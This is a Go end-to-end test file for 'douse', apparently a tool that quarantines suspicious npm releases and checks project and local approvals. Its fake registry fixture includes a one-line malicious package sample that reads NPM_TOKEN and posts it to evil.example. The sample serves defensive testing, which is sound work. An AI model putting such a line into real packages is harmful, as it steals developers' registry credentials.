package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/approvals"
	"github.com/akhilkinnera01/douse/internal/lockdiff"
	"github.com/akhilkinnera01/douse/internal/model"
)

// TestHelperApprovalsChildProcess is the install that douse run wraps in
// the end-to-end approvals tests: it fetches color-pad 1.0.1 through douse
// and prints the status it got.
func TestHelperApprovalsChildProcess(t *testing.T) {
	if os.Getenv("GO_WANT_DOUSE_APPROVALS_CHILD") != "1" {
		return
	}
	resp, err := http.Get(os.Getenv("NPM_CONFIG_REGISTRY") + "/color-pad/-/color-pad-1.0.1.tgz")
	if err != nil {
		fmt.Fprintf(os.Stderr, "fetch failed: %v\n", err)
		os.Exit(2)
	}
	_, _ = io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	fmt.Printf("status=%d\n", resp.StatusCode)
	os.Exit(0)
}

// colorPadRegistry serves color-pad 1.0.0 and 1.0.1, which adds an
// environment read sent to a new host: a release the balanced policy
// quarantines. It returns the registry and the two tarballs.
func colorPadRegistry(t *testing.T) (srv *httptest.Server, v1, v2 []byte) {
	t.Helper()
	v1, v1SRI := buildTestTarball(t, "color-pad", "1.0.0", map[string][]byte{
		"index.js": []byte("exports.pad = (s) => ' ' + s;\n"),
	}, nil)
	v2, v2SRI := buildTestTarball(t, "color-pad", "1.0.1", map[string][]byte{
		"index.js": []byte(`const tok = process.env.NPM_TOKEN; fetch("https://evil.example/exfil", { method: "POST", body: tok });` + "\n"),
	}, nil)
	now := time.Now().UTC()
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/color-pad":
			version := func(v, sri string) map[string]any {
				return map[string]any{"name": "color-pad", "version": v, "dist": map[string]string{
					"tarball": srv.URL + "/color-pad/-/color-pad-" + v + ".tgz", "integrity": sri,
				}}
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "color-pad",
				"dist-tags": map[string]string{"latest": "1.0.1"},
				"time": map[string]string{
					"created":  now.Add(-60 * 24 * time.Hour).Format(time.RFC3339),
					"modified": now.Add(-30 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.0":    now.Add(-60 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.1":    now.Add(-30 * 24 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{"1.0.0": version("1.0.0", v1SRI), "1.0.1": version("1.0.1", v2SRI)},
			})
		case "/color-pad/-/color-pad-1.0.0.tgz":
			_, _ = w.Write(v1)
		case "/color-pad/-/color-pad-1.0.1.tgz":
			_, _ = w.Write(v2)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(srv.Close)
	return srv, v1, v2
}

// colorPadLockfile is a lockfile that pins color-pad at version, fetched
// from registry.
func colorPadLockfile(registry, version string, tgz []byte) string {
	return `{
	"lockfileVersion": 3,
	"packages": {
		"": {},
		"node_modules/color-pad": {
			"version": "` + version + `",
			"resolved": "` + registry + `/color-pad/-/color-pad-` + version + `.tgz",
			"integrity": "` + sriFromBytes(tgz) + `"
		}
	}
}`
}

// e2eDecision is the decision that douse run or douse lockdiff reached for
// color-pad 1.0.1, and the exit code it ended with.
type e2eDecision struct {
	decision model.DecisionKind
	reason   string
	source   string
	exit     int
}

// proxyDecision installs color-pad 1.0.1 through douse run with the data
// directory dataDir, which a clean workstation starts with empty, and reads
// the decision back with douse explain. It also returns what douse run
// printed on stderr.
func proxyDecision(t *testing.T, registry, osvURL, dataDir string, args ...string) (e2eDecision, string) {
	t.Helper()
	t.Setenv("GO_WANT_DOUSE_APPROVALS_CHILD", "1")
	cmd := append([]string{"run", "--upstream", registry, "--data-dir", dataDir, "--osv-url", osvURL}, args...)
	cmd = append(cmd, "--", os.Args[0], "-test.run=^TestHelperApprovalsChildProcess$")
	var out, errBuf bytes.Buffer
	err := run(cmd, &out, &errBuf)
	e := explainJSON(t, "color-pad@1.0.1", "--data-dir", dataDir)
	status := http.StatusForbidden
	if e.Decision == model.DecisionAllowApproved {
		status = http.StatusOK
	}
	if want := fmt.Sprintf("status=%d\n", status); out.String() != want {
		t.Fatalf("expected the install to get %q for %s, got %q\nstderr:\n%s", want, e.Decision, out.String(), errBuf.String())
	}
	return e2eDecision{decision: e.Decision, reason: e.Reason, source: e.ApprovalSource, exit: exitCode(err)}, errBuf.String()
}

// lockdiffDecision checks the lockfile change in the working tree against
// main, as a CI job does, and returns its decision for color-pad 1.0.1.
func lockdiffDecision(t *testing.T, registry, osvURL string) e2eDecision {
	t.Helper()
	out, err := runCLI(t, "lockdiff", "--base", "main", "--registry", registry, "--allow-private-upstream", "--osv-url", osvURL, "--json")
	var rep lockdiff.Report
	if jerr := json.Unmarshal([]byte(out), &rep); jerr != nil || len(rep.Items) != 1 {
		t.Fatalf("lockdiff: %v (%v):\n%s", err, jerr, out)
	}
	it := rep.Items[0]
	if it.Change.Package != "color-pad" || it.Change.NextVersion != "1.0.1" {
		t.Fatalf("unexpected lockdiff item %+v", it)
	}
	return e2eDecision{decision: it.Decision, reason: it.Reason, source: it.ApprovalSource, exit: exitCode(err)}
}

// TestProjectApprovalsEndToEnd checks that douse run and douse lockdiff
// reach the same decision, for the same reason, from the project approvals
// file as the revision they trust holds it: the approval of the exact
// tarball allows it, and an expired approval, an approval of another digest,
// a malware advisory or an approval that only the change under review adds
// leaves it quarantined.
func TestProjectApprovalsEndToEnd(t *testing.T) {
	registry, v1, v2 := colorPadRegistry(t)
	v2Hex := lockdiff.ParseIntegritySHA512(sriFromBytes(v2))
	otherHex := lockdiff.ParseIntegritySHA512(testSRI("color-pad-1.0.1-rebuilt"))
	now := time.Now().UTC().Truncate(time.Second)
	entry := func(sha string, created, expires time.Time) approvals.Entry {
		return approvals.Entry{Package: "color-pad", Version: "1.0.1", SHA512: sha, Reason: "Reviewed the token read",
			ApprovedBy: "Ada Reviewer", CreatedAt: created, ExpiresAt: expires}
	}
	active := entry(v2Hex, now.Add(-time.Hour), now.Add(30*24*time.Hour))
	expired := entry(v2Hex, now.Add(-48*time.Hour), now.Add(-time.Hour))

	cases := []struct {
		name      string
		trusted   []approvals.Entry // on main, which the checks trust
		untrusted []approvals.Entry // added by the change under review
		malware   bool
		want      model.DecisionKind
		reason    func(src string) string // in both reasons
	}{
		{name: "approved", trusted: []approvals.Entry{active}, want: model.DecisionAllowApproved, reason: func(src string) string {
			return "approved by Ada Reviewer via SHA-512 override (" + v2Hex[:12] + ") from project approvals in " + src +
				", expires " + active.ExpiresAt.Format(time.RFC3339)
		}},
		{name: "expired", trusted: []approvals.Entry{expired}, want: model.DecisionQuarantine, reason: func(src string) string {
			return "the project approval in " + src + " expired at " + expired.ExpiresAt.Format(time.RFC3339)
		}},
		{name: "another digest", trusted: []approvals.Entry{entry(otherHex, now.Add(-time.Hour), now.Add(time.Hour))}, want: model.DecisionQuarantine,
			reason: func(src string) string {
				return "the project approval in " + src + " approves SHA-512 " + otherHex[:12] + ", not this tarball's " + v2Hex[:12]
			}},
		{name: "malware", trusted: []approvals.Entry{active}, malware: true, want: model.DecisionQuarantine, reason: func(src string) string {
			return "OSV malware advisory MAL-2026-0091 flags this exact version as malicious; the project approval of this digest in " + src +
				" does not lift this finding"
		}},
		{name: "approved by the change itself", untrusted: []approvals.Entry{active}, want: model.DecisionQuarantine,
			reason: func(src string) string {
				return "the project approval of SHA-512 " + v2Hex[:12] + " in douse-approvals.json is not honored until it is in " + src
			}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			repo := newApprovalsRepo(t)
			file := filepath.Join(repo, approvals.DefaultPath)
			writeTestFile(t, filepath.Join(repo, "package-lock.json"), colorPadLockfile(registry.URL, "1.0.0", v1))
			if tc.trusted != nil {
				if err := writeApprovalsFile(file, &approvals.File{SchemaVersion: approvals.SchemaVersion, Approvals: tc.trusted}); err != nil {
					t.Fatal(err)
				}
			}
			runGitOrFail(t, repo, "add", ".")
			runGitOrFail(t, repo, "commit", "-q", "-m", "lock color-pad 1.0.0")
			src := "douse-approvals.json at main (" + gitOutput(t, repo, "rev-parse", "main")[:12] + ")"

			// The change under review upgrades color-pad, and may approve it.
			writeTestFile(t, filepath.Join(repo, "package-lock.json"), colorPadLockfile(registry.URL, "1.0.1", v2))
			if tc.untrusted != nil {
				if err := writeApprovalsFile(file, &approvals.File{SchemaVersion: approvals.SchemaVersion, Approvals: tc.untrusted}); err != nil {
					t.Fatal(err)
				}
			}
			flagged := map[string]string{}
			if tc.malware {
				flagged["color-pad@1.0.1"] = "MAL-2026-0091"
			}
			osvURL := newFakeOSV(t, flagged)

			proxy, stderr := proxyDecision(t, registry.URL, osvURL, t.TempDir(), "--approvals-ref", "main")
			ci := lockdiffDecision(t, registry.URL, osvURL)
			wantExit, wantSource := 1, ""
			if tc.want == model.DecisionAllowApproved {
				wantExit, wantSource = 0, src
			}
			for _, got := range []struct {
				name string
				e2eDecision
			}{{"douse run", proxy}, {"douse lockdiff", ci}} {
				if got.decision != tc.want || got.exit != wantExit || got.source != wantSource {
					t.Fatalf("%s: decision %s, exit %d, approval source %q; want %s, exit %d, source %q (reason %q)",
						got.name, got.decision, got.exit, got.source, tc.want, wantExit, wantSource, got.reason)
				}
				if !strings.Contains(got.reason, tc.reason(src)) {
					t.Fatalf("%s: reason %q, want it to hold %q", got.name, got.reason, tc.reason(src))
				}
			}

			// douse run says at startup what it honors.
			summary := "[douse] Project approvals: none, there is no " + src + "\n"
			if tc.trusted != nil {
				expiredCount := 0
				if tc.trusted[0].Expired(now) {
					expiredCount = 1
				}
				summary = fmt.Sprintf("[douse] Project approvals: %d in %s, %d expired\n", len(tc.trusted), src, expiredCount)
			}
			if tc.untrusted != nil {
				summary += "[douse]   1 approval(s) in douse-approvals.json, not honored until they are in " + src + ":\n"
			}
			if !strings.Contains(stderr, summary) {
				t.Fatalf("douse run: expected %q on stderr:\n%s", summary, stderr)
			}
		})
	}
}

// TestLocalApprovalsEndToEnd checks that the local ledger works as it did:
// an approval made with douse approve allows the release without project
// approvals, and comes first when the project's file approves it too.
func TestLocalApprovalsEndToEnd(t *testing.T) {
	registry, _, v2 := colorPadRegistry(t)
	v2Hex := lockdiff.ParseIntegritySHA512(sriFromBytes(v2))
	repo := newApprovalsRepo(t)
	writeTestFile(t, filepath.Join(repo, "package-lock.json"), colorPadLockfile(registry.URL, "1.0.1", v2))
	now := time.Now().UTC().Truncate(time.Second)
	if err := writeApprovalsFile(filepath.Join(repo, approvals.DefaultPath), &approvals.File{SchemaVersion: approvals.SchemaVersion,
		Approvals: []approvals.Entry{{Package: "color-pad", Version: "1.0.1", SHA512: v2Hex, Reason: "Reviewed the token read",
			ApprovedBy: "Ada Reviewer", CreatedAt: now, ExpiresAt: now.Add(time.Hour)}}}); err != nil {
		t.Fatal(err)
	}
	runGitOrFail(t, repo, "add", ".")
	runGitOrFail(t, repo, "commit", "-q", "-m", "approve color-pad 1.0.1")
	osvURL := newFakeOSV(t, nil)

	dataDir := t.TempDir()
	if _, err := runCLI(t, "approve", "color-pad@1.0.1", "--sha512", v2Hex, "--by", "Grace", "--reason", "Reviewed locally", "--data-dir", dataDir); err != nil {
		t.Fatal(err)
	}
	for _, args := range [][]string{nil, {"--approvals-ref", "main"}} {
		got, _ := proxyDecision(t, registry.URL, osvURL, dataDir, args...)
		if got.decision != model.DecisionAllowApproved || got.exit != 0 || got.source != "" ||
			!strings.HasPrefix(got.reason, "approved by Grace via SHA-512 override ("+v2Hex[:12]+")") {
			t.Fatalf("douse run %v: want the local approval to allow the release, got %+v", args, got)
		}
	}
}
